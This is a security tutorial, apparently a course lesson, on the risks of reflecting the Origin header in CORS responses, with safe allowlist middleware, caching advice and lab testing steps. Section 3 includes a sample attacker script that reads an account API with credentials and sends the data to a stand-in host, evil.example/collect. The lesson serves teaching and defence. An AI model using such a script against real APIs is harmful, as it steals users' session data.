# Origin Reflection: Risks of Reflecting Origin in CORS

## 1. What Is Origin Reflection?

When a browser sends a cross-origin request, it usually includes the `Origin` header so the server knows which origin initiated the request. The server uses a Cross-Origin Resource Sharing (CORS) policy to decide whether that origin is permitted to read the response. Some systems implement this by **reading the `Origin` value from the request and echoing it verbatim in the `Access-Control-Allow-Origin` (ACAO) response header**.

Reflection can be safe if the server only reflects origins that have been verified against an allowlist. However, if the server reflects **any** `Origin` value, it can inadvertently grant data-reading permission to an attacker's website. The risk becomes much more severe when the response also includes:

```http
Access-Control-Allow-Credentials: true
```

In that case, a malicious page can cause the browser to send requests with matching cookies or authentication credentials, and then read sensitive data from the response if the other CORS conditions are satisfied.

This topic belongs to the advanced CORS section of the browser security module: understanding the boundaries between origin, cookies, SOP, CORS, CSRF, and how to inspect actual headers to avoid turning a data-sharing mechanism into a data leakage vulnerability.

After this lesson, you can:

- Identify unsafe Origin reflection configurations.
- Explain why reflected ACAO combined with credentials can allow an attacker to read user data.
- Design an exact origin allowlist, handling `null` and risky subdomains.
- Configure caching properly for dynamic CORS using `Vary: Origin`.
- Inspect preflight, actual responses, and cookie behavior in the browser.

## 2. What Does CORS Control?

Suppose a frontend application runs at `https://app.example.com` and an API runs at `https://api.example.net`. The two addresses are different origins because their hosts differ. SOP does not by default allow the frontend's JavaScript to read responses from the API. CORS allows the API to declare which origins may read responses.

A simple CORS response may contain:

```http
Access-Control-Allow-Origin: https://app.example.com
```

The browser compares the allowed origin against the origin of the document that initiated the request. If valid and other conditions are met, JavaScript can read the response.

**CORS is a mechanism that controls whether JavaScript in the browser can read cross-origin responses.** It is not user authentication, does not grant backend API access permissions, and does not prevent all requests from being sent. The server must still authenticate sessions/tokens, enforce authorization, and protect state-changing endpoints against CSRF.

### 2.1 ACAO Is Not a Multi-Origin List

`Access-Control-Allow-Origin` accepts a single specific origin value or `*` where appropriate. Do not return a comma-separated list such as:

```http
Access-Control-Allow-Origin: https://app.example.com, https://admin.example.com
```

If an API needs to serve multiple frontends, the server typically picks one origin from an allowlist based on the current request and returns that single ACAO value. This selection step is the point that must be tightly controlled.

## 3. How Origin Reflection Can Become a Vulnerability

An unsafe implementation often has logic similar to:

```javascript
// Dangerous pseudocode: reflects any Origin.
const origin = request.headers.origin;
response.setHeader("Access-Control-Allow-Origin", origin);
response.setHeader("Access-Control-Allow-Credentials", "true");
```

If an attacker hosts a page at `https://evil.example`, that page can call a sensitive API:

```javascript
fetch("https://api.example.com/account", {
  credentials: "include"
})
  .then(response => response.json())
  .then(data => {
    // If CORS permits reading, the data can be exfiltrated.
    fetch("https://evil.example/collect", {
      method: "POST",
      mode: "no-cors",
      body: JSON.stringify(data)
    });
  });
```

If the API reflects `https://evil.example` in ACAO and returns `Access-Control-Allow-Credentials: true`, the browser can allow the attacker's JavaScript to read the response generated within the user's session. Actual cookie/credential conditions must still be satisfied, but the CORS configuration has removed an important protective boundary.

General exploitation flow:

```text
User logs into api.example.com
          │
          ▼
Opens attacker page: https://evil.example
          │
          │ fetch(api.example.com/account, credentials: include)
          ▼
Browser sends request with Origin: https://evil.example
and cookies if cookie policy allows
          │
          ▼
API reflects Origin:
  ACAO: https://evil.example
  ACAC: true
          │
          ▼
Browser accepts CORS response
          │
          ▼
Attacker JavaScript reads sensitive data
          │
          ▼
Data can be sent to attacker's server
```

### 3.1 Why Do Credentials Increase Risk?

In the Fetch API, `credentials: "include"` instructs the browser to consider sending matching credentials for cross-origin requests. For cookies, actual transmission also depends on:

- `Domain` or host-only scope, `Path`, and `Secure`.
- `SameSite` and the site relationship between the source page and the API.
- Third-party cookie policies, partitioning, and browser-specific settings.
- Login state and application policies.

When a response uses credentials, the server must return ACAO as a **specific origin**, never `*`; it must also return `Access-Control-Allow-Credentials: true`. Arbitrary Origin reflection can satisfy this requirement even for an attacker's page.

### 3.2 Preflight Does Not Always Protect the API

A GET request without non-safelisted headers may not require a preflight. The browser sends the request first and only then checks the CORS response. If the response reflects the Origin and allows credentials, the script can read the data.

For requests requiring preflight, OPTIONS generally does not carry the actual request's credentials. If the attacker origin is accepted by preflight, the browser can send the actual request; the actual response also needs matching CORS headers for JavaScript to read it. Thus, configuring only OPTIONS while ignoring the actual response—or vice versa—can produce unintended behavior.

## 4. Common Broken Origin Validation Patterns

Not every bug is verbatim reflection. Many systems attempt to restrict origins using string comparisons, but the checks are insufficiently strict.

| Check Type | Example | Risk |
| --- | --- | --- |
| Reflect any origin | Setting ACAO to `req.headers.origin` without validation. | Any website may be granted read access if other CORS headers also permit it. |
| Substring check | `origin.includes("example.com")` | Accepts `https://example.com.attacker.test`. |
| Unbounded suffix | `origin.endsWith("example.com")` | Can accept `https://evil-example.com`. |
| Allow all subdomains | Accepting any host ending with `.example.com`. | May mistakenly trust third-party-managed subdomains, subdomain takeovers, or legacy apps. |
| Allow `null` | Allowing ACAO to reflect the string `"null"`. | Many unrelated opaque origins share the `null` serialization. |
| Ignore scheme/port | Comparing hostname only. | May allow HTTP or ports outside the trusted environment. |
| Overly broad regex | Regex lacking start/end anchors or host-boundary checks. | May match unintended URLs. |

### 4.1 An Origin Consists of Scheme, Host, and Port

Example origin:

```text
https://app.example.com:8443
└https┘ └app.example.com┘ └8443┘
scheme         host          port
```

The following origins are distinct:

- `https://app.example.com` and `http://app.example.com`: different schemes.
- `https://app.example.com` and `https://app.example.com:8443`: different ports.
- `https://app.example.com` and `https://admin.example.com`: different hosts.

Do not compare hostname alone if the application only trusts a specific HTTPS origin. Nor should you split URL strings manually with simple regexes; use a standard URL parser, then match the normalized origin against an allowlist.

### 4.2 Subdomains Are Not Inherently Trustworthy

An application might allow `https://*.example.com` because it hosts multiple frontends under subdomains. This is only reasonable if the organization controls the lifecycle and security of **every** permitted subdomain.

If `old-app.example.com` is decommissioned while DNS still points to a third-party service, or a subdomain has XSS, an attacker can take over an origin that CORS trusts. From there, even without reflecting arbitrary origins, a wildcard allowlist can create a data-reading path.

Prefer an exact per-origin allowlist. If dynamic subdomains are truly needed, verify domain boundaries with a parser, scheme/port, subdomain ownership, and revocation mechanisms; do not treat a simple suffix check as sufficient.

## 5. `Origin: null` and Documents with Opaque Origins

Some documents do not have a normal origin tuple. For example:

- Pages from `data:` URLs typically have an opaque origin.
- A sandboxed `iframe` lacking `allow-same-origin` can have an opaque origin.
- Certain `file:` contexts or special documents may be represented by origin `null`.

When serialized in headers or events, an opaque origin is typically represented as the string `null`. This **does not mean all documents carrying `null` share the same origin or the same trust level**.

Do not use configurations like:

```http
Access-Control-Allow-Origin: null
Access-Control-Allow-Credentials: true
```

as a blanket way to allow test content or embedded documents. An attacker can create an opaque-origin context in applicable situations and exploit an overly permissive policy. If an application has a legitimate requirement involving opaque origins, design a dedicated data channel and verify the trust model; never use `null` as a sole identity.

## 6. Same-Site, SameSite Cookies, and Origin Reflection

Site and origin are two different concepts. `https://app.example.com` and `https://evil.example.com` can be **same-site yet cross-origin**. If an attacker controls a subdomain, that page can make requests to an API on another subdomain in a same-site context.

Example cookie:

```http
Set-Cookie: session=opaque-value; Domain=example.com; Path=/; Secure; HttpOnly; SameSite=Lax
```

This cookie can apply to matching subdomains. When a page at `evil.example.com` calls an API at `api.example.com`, the two hosts are cross-origin but same-site under the schemeful same-site model. A `SameSite=Lax` cookie may be sent in qualifying same-site requests; the `HttpOnly` attribute prevents JavaScript from reading the cookie directly, but does not stop the browser from sending the cookie automatically.

This makes Origin-reflecting CORS configurations especially dangerous when an organization has poorly controlled subdomains. An attacker controlling a subdomain can:

1. Host a script page on the secondary origin.
2. Call the same-site internal API with `credentials: "include"`.
3. Have session cookies attached automatically by the browser if cookie scope allows.
4. Read the response if the API reflects the secondary origin and allows credentials.

**SameSite does not replace a CORS allowlist.** Likewise, CORS does not replace CSRF tokens or backend permission checks. Use host-only cookies where appropriate, restrict `Domain`, set `Secure`/`HttpOnly`/`SameSite` according to needs, and control each trusted origin individually.

## 7. Safe CORS Configuration Using an Allowlist

Instead of arbitrary reflection, the server should maintain an exact list of origins:

```javascript
const allowedOrigins = new Set([
  "https://app.example.com",
  "https://admin.example.com"
]);

function applyCors(req, res) {
  const origin = req.headers.origin;

  if (origin && allowedOrigins.has(origin)) {
    res.setHeader("Access-Control-Allow-Origin", origin);
    res.setHeader("Vary", "Origin");
    res.setHeader("Access-Control-Allow-Credentials", "true");
  }
}
```

This is a conceptual example. Real systems must decide which endpoints need credentials; do not enable `Access-Control-Allow-Credentials` globally when unnecessary. If the origin is not in the allowlist, do not return ACAO for that origin. You may reject the request depending on business requirements, but remember that omitting ACAO primarily prevents the browser from letting JavaScript read the response; it does not guarantee the request was never sent.

### 7.1 Using a URL Parser When Normalization Is Needed

If the server receives an `Origin` value, define the comparison policy. A valid `Origin` header is normally a serialized origin, not a full URL with a path. A URL parser can be used to validate syntax and normalize, then compare the origin:

```javascript
const allowedOrigins = new Set([
  "https://app.example.com",
  "https://admin.example.com"
]);

function isAllowedOrigin(value) {
  if (typeof value !== "string" || value === "null") return false;

  try {
    const parsed = new URL(value);
    // The Origin header must represent an origin, not a URL with a path.
    if (parsed.origin !== value) return false;
    return allowedOrigins.has(parsed.origin);
  } catch {
    return false;
  }
}
```

A parser helps avoid certain syntax-handling errors, but **does not replace an allowlist**. If IDN origins must be supported, standardize hostname canonicalization between configuration time and comparison time. Never accept wildcards just because the parser can read URLs.

### 7.2 Illustrative Middleware

The example below shows how to handle origin, preflight, and actual requests under a minimal policy. This is Express-style pseudocode and must be adapted for your actual framework and routes:

```javascript
const allowedOrigins = new Set([
  "https://app.example.com",
  "https://admin.example.com"
]);
const allowedMethods = new Set(["GET", "POST", "PUT"]);
const allowedHeaders = new Set([
  "authorization",
  "content-type",
  "x-request-id"
]);

function corsPolicy(req, res, next) {
  const origin = req.get("Origin");
  const allowed = typeof origin === "string" &&
                  allowedOrigins.has(origin);

  // Vary both selected responses by Origin so caches do not mix origins.
  res.vary("Origin");

  if (!allowed) {
    // Do not reflect unknown Origins. Actual requests still go through authz/CSRF.
    if (req.method === "OPTIONS" &&
        req.get("Access-Control-Request-Method")) {
      return res.sendStatus(403);
    }
    return next();
  }

  res.set("Access-Control-Allow-Origin", origin);
  res.set("Access-Control-Allow-Credentials", "true");

  if (req.method !== "OPTIONS" ||
      !req.get("Access-Control-Request-Method")) {
    return next();
  }

  const requestedMethod =
    req.get("Access-Control-Request-Method").toUpperCase();
  const requestedHeaders = (req.get(
    "Access-Control-Request-Headers"
  ) || "")
    .split(",")
    .map(name => name.trim().toLowerCase())
    .filter(Boolean);

  if (!allowedMethods.has(requestedMethod)) return res.sendStatus(405);
  if (!requestedHeaders.every(name => allowedHeaders.has(name))) {
    return res.sendStatus(403);
  }

  res.set("Access-Control-Allow-Methods", "GET, POST, PUT");
  res.set(
    "Access-Control-Allow-Headers",
    "Authorization, Content-Type, X-Request-ID"
  );
  res.set("Access-Control-Max-Age", "600");
  return res.sendStatus(204);
}
```

Key points:

- Only reflect the origin after an exact comparison against the allowlist.
- OPTIONS does not require the actual request's cookies/session; preflight is decided by origin, method, and request headers.
- The actual request still requires authentication, authorization, and CSRF protection.
- Actual responses, including error responses that the frontend needs to read, must pass through the corresponding CORS policy.
- If an endpoint does not require cookies/HTTP credentials, omit `Access-Control-Allow-Credentials` and consider using the appropriate credentials mode.

## 8. `Vary: Origin` and Cache Risks

When a server selects ACAO dynamically based on the `Origin` header, the response can differ between two requests:

```http
Request A:
Origin: https://app.example.com

Response A:
Access-Control-Allow-Origin: https://app.example.com

Request B:
Origin: https://admin.example.com

Response B:
Access-Control-Allow-Origin: https://admin.example.com
```

If a CDN or HTTP cache stores Response A and serves it to Request B without distinguishing `Origin`, the following can occur:

- Mismatched CORS headers, causing legitimate requests to fail.
- Responses being shared across the wrong contexts, especially concerning if personalized content is cached by mistake.

For responses selected by `Origin`, send:

```http
Vary: Origin
```

This header instructs caches to treat `Origin` as a factor in the cache key. It **does not by itself make sensitive responses safe for public caching**. For user/session-specific data, use dedicated cache policies such as `Cache-Control: private` or `no-store` as required.

Preflight responses may additionally depend on `Access-Control-Request-Method` and `Access-Control-Request-Headers`. If a shared HTTP cache stores OPTIONS, consider including these headers in `Vary`. The browser's CORS-preflight cache is a separate cache; do not equate it with a CDN cache.

## 9. How to Test Origin Reflection

Perform testing in a lab environment and only against APIs you control. Prepare:

- A legitimate frontend: `https://app.example.com` or a localhost frontend.
- An unauthorized origin: `https://attacker.invalid`.
- An API with an endpoint returning test data containing no real data.

### 9.1 Inspecting Response Headers

Send a request from the browser to the API and open **DevTools → Network → request → Headers**. Check:

1. Which `Origin` header does the request have?
2. Does the response have `Access-Control-Allow-Origin`?
3. Is ACAO an exact origin or a wildcard?
4. Is `Access-Control-Allow-Credentials: true` present?
5. If origin is dynamic, is `Vary: Origin` present?
6. Does the actual response have the same policy as OPTIONS?

Do not inspect only OPTIONS requests. For simple requests, preflight may not appear; the actual response must still be checked.

### 9.2 Using curl to Check Server Logic

curl does not enforce SOP/CORS like a browser, but it is useful to see how the server responds to a simulated `Origin` header:

```bash
curl -i https://api.example.com/account \
  -H "Origin: https://attacker.invalid"
```

Also test a valid origin:

```bash
curl -i https://api.example.com/account \
  -H "Origin: https://app.example.com"
```

Expected results:

- The valid origin receives the exact ACAO according to policy.
- The unauthorized origin is not reflected.
- If the endpoint requires credentials, ACAC is granted only to valid origins.
- Personalized responses are not publicly cached.

Because curl lets you set any `Origin` header manually, it **does not prove a browser can read the response**. To verify CORS exploitation, test from a real document on another origin inside a browser.

### 9.3 Safe Browser Testing

In a lab, create a page at an attacker origin you manage:

```javascript
fetch("https://api.example.com/test-profile", {
  credentials: "include"
})
  .then(response => response.text())
  .then(text => {
    document.querySelector("#result").textContent = text;
  })
  .catch(error => {
    document.querySelector("#result").textContent =
      "Browser blocked reading response: " + error;
  });
```

The endpoint returns only a mock string containing no personal data. When the API reflects arbitrary origins and enables credentials, the browser can let the attacker page read the response if matching cookies are sent. Then fix the server to allow only valid origins and re-run; the browser will no longer allow the attacker origin to read the response.

Do not test on other people's accounts or APIs. When testing real systems, use approved test accounts and dummy data.

## 10. Origin Reflection Review Checklist

| Item | Question to Answer |
| --- | --- |
| Origin source | Does the server read the `Origin` header? Is there any code path reflecting it directly? |
| Allowlist | Does the trusted origin list match exact scheme/host/port? |
| Credentials | Does the endpoint actually need `Access-Control-Allow-Credentials: true`? |
| Cookies | Do cookies have an overly broad `Domain`, improper `SameSite`, or missing `Secure`/`HttpOnly`? |
| Subdomains | Are there legacy, partner-managed, or takeover/XSS-prone subdomains in the allowlist? |
| Opaque origin | Does the server accept `null` without a clear trust model? |
| Preflight | Does OPTIONS restrict methods/headers properly? Does it inadvertently allow arbitrary origins? |
| Actual response | Do success and error responses have consistent ACAO/ACAC? |
| Cache | Does dynamic ACAO have `Vary: Origin`? Do personalized responses have an appropriate cache policy? |
| Backend security | Does the API have authentication, authorization, and CSRF protection independent of CORS? |
| Logging | Are rejected origins and CORS policy changes logged to detect anomalous configurations? |

## 11. Self-Check Questions

1. Why is arbitrary `Access-Control-Allow-Origin` reflection more dangerous when paired with `Access-Control-Allow-Credentials: true`?
2. Does a simple GET request require a preflight before the browser sends it? If the CORS response is invalid, might the server have already processed the request?
3. Why is `Origin: null` not a safe identity to put in an allowlist?
4. What risk can two same-site but cross-origin subdomains create if a cookie has `Domain=example.com` and the API reflects origins?
5. Why is checking `origin.endsWith("example.com")` not strict enough?
6. What problem does `Vary: Origin` solve? Does it replace `Cache-Control: private` or `no-store`?
7. Does sending an `Origin` header with curl and receiving a successful response prove that a browser allows JavaScript to read the response?
8. Does CORS replace CSRF tokens, authentication, or backend authorization?

## 12. Summary

**Origin reflection** is only safe when the server reflects an origin already verified against an allowlist. If the server echoes any `Origin` while also allowing credentials, an attacker website can cause the browser to send requests with matching credentials and then read sensitive responses. String-matching bugs, trusting all subdomains, or accepting `null` can all expand the trust boundary beyond what was intended.

Use an exact allowlist by scheme, host, and port; enable credentials only when needed; do not trust `Origin` as user identity; set `Vary: Origin` for dynamically selected responses; control cookies, subdomains, and caching; and keep authentication, authorization, and CSRF protection on the backend. Finally, verify both OPTIONS and actual responses in a real browser, because CORS is a browser-enforced policy rather than a standalone API protection layer.
